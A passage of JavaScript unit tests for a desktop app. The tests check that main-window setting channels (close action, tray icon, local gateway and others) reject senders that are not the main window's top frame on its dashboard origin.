      { sender: { session }, senderFrame: { url: "http://localhost:5476/instances" } },
      "http://localhost:7779",
    ),
    /restricted to the local dashboard/,
  );
  assert.equal(purges.length, 0);
});

// ── close-action:* (#12204), tray-icon:* and minimize-to-tray:* (#21924) ────
//
// The settings sit in the MAIN window's Settings, beside its close button, so
// every channel answers only that window's own top frame on its dashboard
// origin, including a main window on a configured REMOTE gateway. Connection
// windows never do.

const MAIN_WINDOW_SETTING_CHANNELS = [
  ["close-action:get", []],
  ["close-action:set", ["quit"]],
  ["tray-icon:get", []],
  ["tray-icon:set", [false]],
  ["minimize-to-tray:get", []],
  ["minimize-to-tray:set", [true]],
  ["pet-content-protection:get", []],
  ["pet-content-protection:set", [false]],
  ["local-gateway:get", []],
  ["local-gateway:set", [false]],
];
const MAIN_WINDOW_ONLY = (channel) => ({
  message: `${channel} is restricted to the main window's dashboard`,
});

// A harness whose main window is `main`, with the sender mapped to `owner`.
function closeActionHarness({ mainBackendUrl = "http://localhost:5476", owner = "main", ...rest } = {}) {
  const h = harness(rest);
  const main = { fake: "main-window", _mcBackendUrl: mainBackendUrl };
  const other = { fake: "connection-window", _mcBackendUrl: "http://localhost:6100" };
  h.windows.getMainWindow = () => main;
  h.windows.windowForWebContents = () => (owner === "main" ? main : owner === "other" ? other : null);
  h.registrar.registerShell();
  return h;
}

// A top-frame sender on `url`.
function mainFrameEvent(url = "http://localhost:5476/settings") {
  const frame = { url };
  return { sender: { id: "main-view", mainFrame: frame }, senderFrame: frame };
}

function assertCloseActionRefused(h, channel) {
  assert.equal(
    h.windowCalls.some(([name]) => ["closeAction.", "trayIcon.", "petContentProtection."].some((p) => name.startsWith(p))),
    false,
    `${channel}: a refused sender must not read or write the setting`,
  );
  assert.equal(
    h.store.writes.some(([key]) => key === "runLocalGateway"),
    false,
    `${channel}: a refused sender must not write the local-gateway choice`,
  );
}

test("close-action channels answer the main window's dashboard, including on a remote gateway", async () => {
  for (const [mainBackendUrl, wslGatewayLocal, primaryPortOwner] of [
    ["http://localhost:5476", true, "kirocrew"],
    // A main window connected to a configured remote host through a tunnel:
    // the three-gate check would refuse it, this one must not.
    ["http://localhost:5476", false, "foreign"],
  ]) {
    const h = closeActionHarness({ mainBackendUrl, wslGatewayLocal, primaryPortOwner });
    const url = `${mainBackendUrl}/settings`;
    assert.equal(await h.handlers.get("close-action:get")(mainFrameEvent(url)), "background");
    assert.equal(await h.handlers.get("close-action:set")(mainFrameEvent(url), "quit"), "quit");
    assert.deepEqual(lastCall(h.windowCalls, "closeAction.set"), ["closeAction.set", "quit"]);
    // The registrar never writes the store itself: the window facade does.
    assert.equal(h.store.writes.some(([key]) => key === "closeAction"), false);
  }
});

test("main-window setting channels refuse every sender that is not the main window", async () => {
  for (const [channel, args] of MAIN_WINDOW_SETTING_CHANNELS) {
    for (const owner of ["other", null]) {
      const h = closeActionHarness({ owner });
      await assert.rejects(() => h.handlers.get(channel)(mainFrameEvent(), ...args), MAIN_WINDOW_ONLY(channel));
      assertCloseActionRefused(h, channel);
    }
  }
});

test("main-window setting channels refuse a subframe of the main window", async () => {
  for (const [channel, args] of MAIN_WINDOW_SETTING_CHANNELS) {
    const h = closeActionHarness();
    const event = mainFrameEvent();
    event.senderFrame = { url: "http://localhost:5476/embedded" }; // not sender.mainFrame
    await assert.rejects(() => h.handlers.get(channel)(event, ...args), MAIN_WINDOW_ONLY(channel));
    assertCloseActionRefused(h, channel);
  }
});

test("main-window setting channels refuse a main window navigated off its dashboard", async () => {
  for (const [channel, args] of MAIN_WINDOW_SETTING_CHANNELS) {
    for (const url of ["https://remote.example/settings", "http://localhost:6100/settings", "about:blank", ""]) {
      const h = closeActionHarness();
      await assert.rejects(() => h.handlers.get(channel)(mainFrameEvent(url), ...args), MAIN_WINDOW_ONLY(channel));
      assertCloseActionRefused(h, channel);
    }
  }
});

test("main-window setting channels refuse when there is no main window", async () => {
  for (const [channel, args] of MAIN_WINDOW_SETTING_CHANNELS) {
    const h = closeActionHarness();
    h.windows.getMainWindow = () => null;
    await assert.rejects(() => h.handlers.get(channel)(mainFrameEvent(), ...args), MAIN_WINDOW_ONLY(channel));
    assertCloseActionRefused(h, channel);
  }
});

test("local-gateway channels answer the main window's dashboard, including on a remote gateway", async () => {
  const h = closeActionHarness({ wslGatewayLocal: false, primaryPortOwner: "foreign" });
  assert.equal(await h.handlers.get("local-gateway:get")(mainFrameEvent()), true);
  assert.equal(await h.handlers.get("local-gateway:set")(mainFrameEvent(), false), false);
  assert.equal(h.store.data.runLocalGateway, false);
});

test("tray-icon channels answer the main window's dashboard, including on a remote gateway", async () => {
  const h = closeActionHarness({ wslGatewayLocal: false, primaryPortOwner: "foreign" });
  assert.deepEqual(await h.handlers.get("tray-icon:get")(mainFrameEvent()), { show: true, canHide: false });
  assert.deepEqual(await h.handlers.get("tray-icon:set")(mainFrameEvent(), false), { show: false, canHide: true });
  assert.deepEqual(lastCall(h.windowCalls, "trayIcon.set"), ["trayIcon.set", false]);
  assert.equal(h.store.writes.some(([key]) => key === "showTrayIcon"), false);
});

test("close-action channels never run the port-owner probe", async () => {
  const h = closeActionHarness();
  let probes = 0;
  h.gateway.probePrimaryPortOwner = () => { probes += 1; return Promise.resolve("kirocrew"); };
  await h.handlers.get("close-action:get")(mainFrameEvent());
  await h.handlers.get("close-action:set")(mainFrameEvent(), "quit");
  assert.equal(probes, 0, "the check is synchronous so no write waits on a probe");
});
